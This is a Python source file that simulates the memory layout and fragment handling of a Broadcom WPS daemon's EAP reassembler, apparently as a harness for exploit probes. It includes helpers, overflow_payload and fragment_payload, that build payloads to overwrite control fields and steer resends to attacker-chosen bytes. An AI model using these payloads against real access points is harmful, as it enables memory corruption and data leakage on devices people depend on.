"""Offline model of the Broadcom ``ap_eap_sm`` reassembler.

Why this exists
---------------
Every probe in this directory drives the same state machine, and every failure
so far has been a *state* failure — a stale EAP id, a FACK consumed out of
order, a completion that re-armed ``last_sent``. Those are cheap to find
offline and expensive to find on a target that reboots on a bad pointer.

The model is derived from the bundled Broadcom reference in this directory:

  ``ap_eap_sm.c``       ap_eap_sm_process_sta_msg / _process_frag / _sendFACK /
                        _sendNextFrag / _sendEapol / _check_timer /
                        _process_timeout / _resend_last_sent
  ``eap_defs.h``        WpsEapHdr, EAP_WPS_FRAG_MAX, MF/LF flags
  ``h_wps_apapi.h``     EAP_MAX_RESEND_COUNT, ap_eap_state_t

and cross-checked against the shipped SPC115 ARM binary (``sub_2A95C``), whose
decompilation fixes the object layout:

    state + 0x814  frags_received[2048]
    state + 0x1014 total_bytes_to_recv      (frags + 0x800)
    state + 0x1018 total_received           (frags + 0x804)
    state + 0x101C next_frag_to_send        (frags + 0x808)
    state + 0x1020 frag_size                (frags + 0x80C)
    state + 0x1030 last_sent                (frags + 0x81C)
    state + 0x1034 last_sent_len            (frags + 0x820)
    state + 0x1048 parse_msg                (frags + 0x834)
    state + 0x104C send_data                (frags + 0x838)
    state + 0x1050 eap_frag_threshold       (frags + 0x83C)

The object is 0x1054 bytes and ``frags_received`` ends exactly where the
control words begin, so an over-long copy lands on live state with no padding
in between. The model therefore keeps the object in a real bytearray rather
than in named attributes: an out-of-bounds copy must clobber the tail fields
the same way the daemon's memcpy does, or the model is worthless.

What is *not* modelled
----------------------
``wps_processMsg`` is not in the bundled source and not in the shipped binary's
symbol table — it lives in the WPS core that Broadcom did not publish. Its
return value is the single most important unknown in the resend design, so it
is injected as a callback (``protocol``) instead of being guessed. ``None``
models a target where every completion produces a send; a callable lets a test
assert what a given target behaviour would do to ``last_sent``.
"""
from __future__ import annotations

import struct
from dataclasses import dataclass, field
from typing import Callable, Optional

# --------------------------------------------------------------------------
# constants, all taken verbatim from the bundled headers
# --------------------------------------------------------------------------

ETHER_TYPE_8021X = 0x888E
EAPOL_HEADER_LEN = 18               # ether(14) + 802.1X(4)
WPS_HDR_LEN = 14                    # sizeof(WpsEapHdr)
WPS_DATA_OFFSET = EAPOL_HEADER_LEN + WPS_HDR_LEN      # 32, ap_eap_sm.c:76
EAP_WPS_LF_OFFSET = 2                                  # eap_defs.h
EAP_WPS_FRAG_MAX = 1398                                # eap_defs.h
EAP_MAX_RESEND_COUNT = 5                               # h_wps_apapi.h
WPS_FIVE_SECONDS_TIMEOUT = 5                           # ap_eap_sm.c:92
WPS_EAP_DATA_MAX_LENGTH = 2048                         # eap_defs.h

EAP_CODE_REQUEST = 1
EAP_CODE_RESPONSE = 2
EAP_CODE_SUCCESS = 3
EAP_CODE_FAILURE = 4

EAP_TYPE_IDENTITY = 1
EAP_TYPE_WPS = 254

WPS_START = 0x01
WPS_ACK = 0x02
WPS_NACK = 0x03
WPS_MSG = 0x04
WPS_DONE = 0x05
WPS_FRAG_ACK = 0x06

FLAG_MF = 0x01
FLAG_LF = 0x02

# ap_eap_state_t
INIT = 0
EAPOL_START_SENT = 1
EAP_START_SEND = 2
PROCESSING_PROTOCOL = 3
REG_SUCCESSFUL = 4
REG_FAILED = 5
EAP_TIMEOUT = 6
EAP_FAILURED = 7

# return codes observed in sub_2A95C
EAP_FAILURE = 4
WPS_ERR_GENERIC = 4105          # 0x1009
WPS_CONT = 4114                 # 0x1012
WPS_AP_M2D_READY_CONT = 4120    # 0x1018

# --------------------------------------------------------------------------
# object layout
# --------------------------------------------------------------------------

STATE_SIZE = 0x1054
FRAGS_OFF = 0x814

FIELD = {
    "total_bytes_to_recv": 0x1014,
    "total_received": 0x1018,
    "next_frag_to_send": 0x101C,
    "frag_size": 0x1020,
    "ap_m2d_len": 0x1024,
    "ap_m2d_data": 0x1028,
    "flags": 0x102C,
    "last_sent": 0x1030,
    "last_sent_len": 0x1034,
    "resent_count": 0x1038,
    "last_check_time": 0x103C,
    "send_count": 0x1040,
    "mc_dev": 0x1044,
    "parse_msg": 0x1048,
    "send_data": 0x104C,
    "eap_frag_threshold": 0x1050,
}
MSG_TO_SEND_OFF = 0x10          # state + 16, the FACK / fragmented-send buffer
EAP_ID_OFF = 0x0F               # state + 15, apEapState->eap_id (uint8)
STATE_OFF = 0x00                # state + 0,  apEapState->state (uint32)


@dataclass
class TxFrame:
    """One call to ``send_data(buf, len)``."""

    addr: int
    length: int
    data: bytes
    kind: str


class StateMemory:
    """The daemon's address space, or as much of it as a test needs.

    ``base`` is the link-time address of the state object and ``window`` is how
    much contiguous memory after it the model will let a copy walk into. The
    object is 0x1054 bytes but sits in .bss, so an over-long copy does not
    fault — it silently rewrites whatever follows. Modelling that as a wider
    backing buffer is the difference between a model that reproduces the bug
    and one that reports a crash the daemon would not have had.

    Addresses outside the window are rejected unless seeded with
    :meth:`map_region`; that keeps a test from wandering into unmapped memory
    without noticing.
    """

    def __init__(self, base: int = 0x81F0C792, window: int = 0x20000):
        self.base = base
        self.size = STATE_SIZE
        self.window = window
        self.mem = bytearray(window)
        self.regions: dict[int, bytearray] = {}

    # -- raw access ------------------------------------------------------
    def _region(self, addr: int, length: int) -> tuple[bytearray, int]:
        for start, buf in self.regions.items():
            if start <= addr and addr + length <= start + len(buf):
                return buf, addr - start
        if addr >= self.base and addr + length <= self.base + self.window:
            return self.mem, addr - self.base
        raise MemoryError(f"unmapped access at 0x{addr:08x}+{length}")

    def read(self, addr: int, length: int) -> bytes:
        buf, off = self._region(addr, length)
        return bytes(buf[off:off + length])

    def write(self, addr: int, data: bytes) -> None:
        buf, off = self._region(addr, len(data))
        buf[off:off + len(data)] = data

    def map_region(self, addr: int, data: bytes) -> None:
        self.regions[addr] = bytearray(data)

    # -- field helpers ---------------------------------------------------
    def u8(self, off: int) -> int:
        return self.mem[off]

    def set_u8(self, off: int, val: int) -> None:
        self.mem[off] = val & 0xFF

    def u32(self, off: int) -> int:
        return struct.unpack_from(">I", self.mem, off)[0]

    def set_u32(self, off: int, val: int) -> None:
        struct.pack_into(">I", self.mem, off, val & 0xFFFFFFFF)

    def addr_of(self, off: int) -> int:
        return self.base + off


def build_frame(eap_id: int, payload: bytes = b"", *,
                opcode: int = WPS_MSG, declared: Optional[int] = None,
                mf: bool = False, src: bytes = b"\x02\x00\x00\x00\x00\x01",
                dst: bytes = b"\x02\x00\x00\x00\x00\x02") -> bytes:
    """One Ethernet frame as ``ap_eap_sm_process_sta_msg`` sees it."""
    flags = (FLAG_MF if mf else 0) | (FLAG_LF if declared is not None else 0)
    body = (struct.pack(">H", declared) if declared is not None else b"") + payload
    eap_len = WPS_HDR_LEN + len(body)
    if eap_len > 0xFFFF:
        raise ValueError("EAP length overflows 16 bits")
    wps = (struct.pack(">BBH", EAP_CODE_RESPONSE, eap_id & 0xFF, eap_len)
           + bytes([EAP_TYPE_WPS]) + b"\x00\x37\x2a" + struct.pack(">I", 1)
           + bytes([opcode, flags]) + body)
    eapol = struct.pack(">BBH", 2, 0, len(wps)) + wps
    return dst + src + struct.pack(">H", ETHER_TYPE_8021X) + eapol


@dataclass
class Result:
    code: int
    note: str = ""
    sent: list[TxFrame] = field(default_factory=list)

    def __str__(self) -> str:
        return f"{self.code} ({self.note})" if self.note else str(self.code)


class ApEapSm:
    """Model of one ``wps_monitor`` EAP/WSC state machine instance.

    Parameters
    ----------
    base:
        Link-time address of the state object. Only matters for resend tests.
    protocol:
        Stand-in for ``wps_processMsg``. Called as
        ``protocol(in_data, in_len) -> int`` and must return a WPS code.
        ``None`` means "the target always answers", i.e. every completion
        produces a send — the pessimistic default.
    """

    def __init__(self, base: int = 0x81F0C792,
                 protocol: Optional[Callable[[bytes, int], int]] = None):
        self.m = StateMemory(base)
        self.protocol = protocol
        self.tx: list[TxFrame] = []
        self.state = INIT
        self.eap_id = 0
        self.sent_msg_id = 0
        self.m.set_u32(FIELD["eap_frag_threshold"], EAP_WPS_FRAG_MAX)
        self.m.set_u32(FIELD["next_frag_to_send"], self.msg_to_send_addr)

    # -- address helpers -------------------------------------------------
    @property
    def msg_to_send_addr(self) -> int:
        return self.m.addr_of(MSG_TO_SEND_OFF)

    @property
    def frags_addr(self) -> int:
        return self.m.addr_of(FRAGS_OFF)

    def open_session(self, eap_id: int) -> None:
        """Put the model where a live session starts: AP sent WSC_START.

        ``ap_eap_sm_startWPSReg`` sets ``eap_id = 1`` and the daemon is in
        ``EAP_START_SEND`` once the START message has gone out.
        """
        self.state = EAP_START_SEND
        self.eap_id = eap_id & 0xFF
        self.m.set_u8(EAP_ID_OFF, self.eap_id)
        self.sent_msg_id = WPS_START
        self.set_field("last_sent", self.msg_to_send_addr)
        self.set_field("last_sent_len", WPS_DATA_OFFSET)
        self.set_field("last_check_time", 0)
        self.set_field("send_count", 0)
        self.set_field("resent_count", 0)

    def field(self, name: str) -> int:
        return self.m.u32(FIELD[name])

    def set_field(self, name: str, val: int) -> None:
        self.m.set_u32(FIELD[name], val)

    # -- the send path ---------------------------------------------------
    def send_eapol(self, buf_addr: int, eap_len: int, kind: str) -> None:
        """``ap_eap_sm_sendEapol``: build 18 bytes of header, transmit,
        then record ``last_sent`` / ``last_sent_len``.

        The ordering matters: ``last_sent`` is written *after* the send, so a
        send that faults never updates it, and a send that succeeds always
        overwrites whatever the overflow put there.
        """
        total = EAPOL_HEADER_LEN + eap_len
        # sendEapol rewrites the 18-byte EAPOL header in place before sending.
        hdr = (b"\x00" * 6 + b"\x00" * 6 + struct.pack(">H", ETHER_TYPE_8021X)
               + struct.pack(">BBH", 2, 0, eap_len))
        try:
            self.m.write(buf_addr, hdr)
            data = self.m.read(buf_addr, total)
        except MemoryError:
            self.tx.append(TxFrame(buf_addr, total, b"", f"{kind}:unmapped"))
            raise
        self.tx.append(TxFrame(buf_addr, total, data, kind))
        if not (self.field("flags") & 1):        # WPS_AP_M2D_READY
            self.set_field("send_count", self.field("send_count") + 1)
        self.set_field("last_sent", buf_addr)
        self.set_field("last_sent_len", total)

    def send_fack(self) -> None:
        """``ap_eap_sm_sendFACK`` — 14-byte WPS header from ``msg_to_send``."""
        self.send_eapol(self.msg_to_send_addr, WPS_HDR_LEN, "fack")

    def send_next_frag(self) -> None:
        """``ap_eap_sm_sendNextFrag`` — header at ``next_frag-32``."""
        nf = self.field("next_frag_to_send")
        threshold = self.field("eap_frag_threshold")
        max_to_send = min(self.field("frag_size"), threshold)
        self.send_eapol(nf - WPS_DATA_OFFSET, WPS_HDR_LEN + max_to_send, "frag")

    def resend_last_sent(self) -> None:
        """``ap_eap_sm_resend_last_sent`` — the only send that does not
        rewrite the 18-byte header, and therefore the only one that can
        transmit attacker-chosen bytes."""
        addr = self.field("last_sent")
        length = self.field("last_sent_len")
        data = self.m.read(addr, length)
        self.tx.append(TxFrame(addr, length, data, "resend"))
        self.set_field("resent_count", self.field("resent_count") + 1)

    # -- timer path ------------------------------------------------------
    def check_timer(self, now: int) -> int:
        """``ap_eap_sm_check_timer`` — returns WPS_CONT or EAP_TIMEOUT."""
        if self.field("send_count") != 0:
            self.set_field("last_check_time", now)
            self.set_field("send_count", 0)
            return WPS_CONT
        if (now - self.field("last_check_time")) < WPS_FIVE_SECONDS_TIMEOUT:
            return WPS_CONT
        self.set_field("last_check_time", now)
        if self.sent_msg_id == 0:
            return WPS_CONT
        return self.process_timeout()

    def process_timeout(self) -> int:
        """``ap_eap_sm_process_timeout``."""
        if self.field("last_sent_len") == 0:
            return EAP_TIMEOUT
        if self.field("resent_count") <= EAP_MAX_RESEND_COUNT:
            self.resend_last_sent()
            return WPS_CONT
        return EAP_TIMEOUT

    # -- reassembly ------------------------------------------------------
    def process_frag(self, frame: bytes) -> Optional[int]:
        """``ap_eap_sm_process_frag`` — the vulnerable copy.

        Returns ``None`` when the fragment was consumed and a FACK went out,
        ``EAP_FAILURE`` when the length check rejected it, and ``0`` when the
        reassembly completed and the caller should dispatch the message.
        """
        eap_len = struct.unpack_from(">H", frame, 20)[0]
        wps_len = (eap_len - WPS_HDR_LEN) & 0xFFFFFFFF
        total_received = self.field("total_received")
        wps_data_received = total_received - WPS_HDR_LEN
        if self.field("total_bytes_to_recv") < (wps_data_received + wps_len) & 0xFFFFFFFF:
            return EAP_FAILURE

        lf_bytes = 0
        if total_received == 0:
            self.m.write(self.frags_addr, frame[18:18 + WPS_HDR_LEN])
            self.set_field("total_received", WPS_HDR_LEN)
            lf_bytes = EAP_WPS_LF_OFFSET

        dest = self.frags_addr + self.field("total_received")
        length = (wps_len - lf_bytes) & 0xFFFFFFFF
        self.m.write(dest, frame[WPS_DATA_OFFSET + lf_bytes:
                                  WPS_DATA_OFFSET + lf_bytes + length])
        self.set_field("total_received",
                       self.field("total_received") + length)

        if frame[31] & FLAG_MF:
            self.eap_id = (self.eap_id + 1) & 0xFF
            self.m.set_u8(EAP_ID_OFF, self.eap_id)
            self.send_fack()
            return None

        # last fragment: rewrite the reassembled header's length field
        total = self.field("total_received")
        struct.pack_into(">H", self.m.mem, FRAGS_OFF + 2, total & 0xFFFF)
        return 0

    def process_sta_msg(self, frame: bytes) -> Result:
        """``ap_eap_sm_process_sta_msg`` — dispatch, in the binary's order."""
        if len(frame) < WPS_DATA_OFFSET:
            return Result(WPS_ERR_GENERIC, "short frame")
        if struct.unpack_from(">H", frame, 12)[0] != ETHER_TYPE_8021X:
            return Result(WPS_ERR_GENERIC, "not 802.1X")
        if frame[15] == 2:                     # EAPOL-Logoff
            return Result(WPS_CONT, "logoff")
        if frame[15] != 0:
            return Result(WPS_ERR_GENERIC, "not EAP-Packet")

        code, eap_id, eap_type = frame[18], frame[19], frame[22]
        opcode, flags = frame[30], frame[31]

        if code != EAP_CODE_RESPONSE:
            return Result(WPS_ERR_GENERIC, "not a response")

        # ap_eap_sm_sta_retrans, in the binary's order. While a reassembly or
        # an outgoing fragment run is active, any id except eap_id-1 is
        # accepted; the FACK is stamped from the daemon's own counter. Only
        # outside that window is a mismatched id a bogus-id failure.
        fragmenting = self.field("next_frag_to_send") != self.msg_to_send_addr
        reassembling = (self.field("total_bytes_to_recv") != 0
                        or bool(flags & FLAG_MF))
        if eap_type == EAP_TYPE_WPS and (fragmenting or reassembling):
            if eap_id == (self.eap_id - 1) & 0xFF:
                return Result(WPS_CONT, "retransmission ignored")
        elif eap_id != self.eap_id:
            if eap_id == (self.eap_id - 1) & 0xFF:
                return Result(WPS_CONT, "retransmission ignored")
            return Result(WPS_ERR_GENERIC, "bogus eap id")

        self.set_field("resent_count", 0)

        # FRAGMENTING: only a FRAG_ACK advances, unless the pending fragment
        # run is exhausted.
        if eap_type == EAP_TYPE_WPS and self.field("next_frag_to_send") != self.msg_to_send_addr:
            if opcode == WPS_FRAG_ACK:
                threshold = self.field("eap_frag_threshold")
                advance = threshold
                sent = threshold
                if self.field("next_frag_to_send") == self.msg_to_send_addr + EAPOL_HEADER_LEN:
                    sent -= EAP_WPS_LF_OFFSET
                    advance += WPS_HDR_LEN
                self.set_field("next_frag_to_send",
                               self.field("next_frag_to_send") + advance)
                self.set_field("frag_size", self.field("frag_size") - sent)
                self.eap_id = (self.eap_id + 1) & 0xFF
                self.m.set_u8(EAP_ID_OFF, self.eap_id)
                self.send_next_frag()
                return Result(WPS_CONT, "next fragment")
            if opcode == WPS_MSG:
                if self.field("frag_size") < self.field("eap_frag_threshold"):
                    self.set_field("next_frag_to_send", self.msg_to_send_addr)
                    self.set_field("frag_size", 0)
                else:
                    return Result(WPS_CONT, "not a FRAG_ACK, ignored")

        if eap_type != EAP_TYPE_WPS:
            return Result(WPS_ERR_GENERIC, "not expanded WPS")

        # First fragment must announce a total, and on SPC115 that total is
        # capped at 0x800. SPC130/150 have no such branch — see
        # cap_declared_total.
        if self.field("total_bytes_to_recv") == 0:
            if not flags & FLAG_LF:
                return Result(EAP_FAILURE, "first fragment without LF")
            declared = struct.unpack_from(">H", frame, WPS_DATA_OFFSET)[0]
            if self.cap_declared_total and declared > WPS_EAP_DATA_MAX_LENGTH:
                return Result(EAP_FAILURE, "declared total above 0x800")
            self.set_field("total_bytes_to_recv", declared)

        ret = self.process_frag(frame)
        if ret is None:
            return Result(WPS_CONT, "fragment accepted, FACK sent")
        if ret != 0:
            return Result(ret, "fragment rejected")
        self.set_field("total_received", 0)
        self.set_field("total_bytes_to_recv", 0)

        # completion: this is where last_sent either survives or is lost
        return self.complete()

    # -- completion ------------------------------------------------------
    cap_declared_total = True    # SPC115 behaviour; set False for SPC130/150

    def complete(self) -> Result:
        """Model of the ``case EAP_START_SEND / PROCESSING_PROTOCOL`` arm.

        ``in_len`` is recomputed from the reassembled header, exactly as the
        binary does (``ntohs(frags+2) - 14``), so a wrapped ``total_received``
        produces the same nonsense length it produces on the daemon.
        """
        in_len = (struct.unpack_from(">H", self.m.mem, FRAGS_OFF + 2)[0]
                  - WPS_HDR_LEN) & 0xFFFFFFFF
        in_data = self.m.read(self.frags_addr + WPS_HDR_LEN,
                              min(in_len, self.m.window - FRAGS_OFF - WPS_HDR_LEN))
        self.eap_id = (self.eap_id + 1) & 0xFF
        self.m.set_u8(EAP_ID_OFF, self.eap_id)
        self.set_field("flags", self.field("flags") & ~1)

        if self.protocol is None:
            # pessimistic default: the daemon answers every completion
            self.send_eapol(self.msg_to_send_addr + EAP_WPS_LF_OFFSET, WPS_HDR_LEN, "msg")
            return Result(WPS_CONT, "completion sent (default protocol)")

        code = self.protocol(in_data, in_len)
        if code == WPS_CONT:
            return Result(WPS_CONT, "completion produced no send")
        if code == WPS_AP_M2D_READY_CONT:
            self.send_eapol(self.msg_to_send_addr + EAP_WPS_LF_OFFSET, WPS_HDR_LEN, "m2d")
            return Result(WPS_CONT, "m2d sent")
        if code == 0:
            self.send_eapol(self.msg_to_send_addr + EAP_WPS_LF_OFFSET, WPS_HDR_LEN, "msg")
            return Result(WPS_CONT, "success sent")
        return Result(code, "protocol error -> EAP-Failure")


def overflow_payload(writes: dict[int, bytes], filler: int = 0x41) -> bytes:
    """Payload bytes that land ``writes`` at their struct offsets.

    Data byte 0 lands at ``frags_received[14]`` because the first fragment's
    copy skips the 14-byte WpsEapHdr it already stored.
    """
    if not writes:
        raise ValueError("no writes")
    if min(writes) < WPS_HDR_LEN:
        raise ValueError("writes below the header copy are unreachable")
    end = max(off + len(v) for off, v in writes.items())
    payload = bytearray([filler]) * (end - WPS_HDR_LEN)
    for off, val in writes.items():
        payload[off - WPS_HDR_LEN:off - WPS_HDR_LEN + len(val)] = val
    return bytes(payload)


def fragment_payload(payload: bytes) -> list[bytes]:
    """Split an overflow payload into wire-sized WPS fragments."""
    return [payload[o:o + EAP_WPS_FRAG_MAX] for o in range(0, len(payload), EAP_WPS_FRAG_MAX)] or [b""]
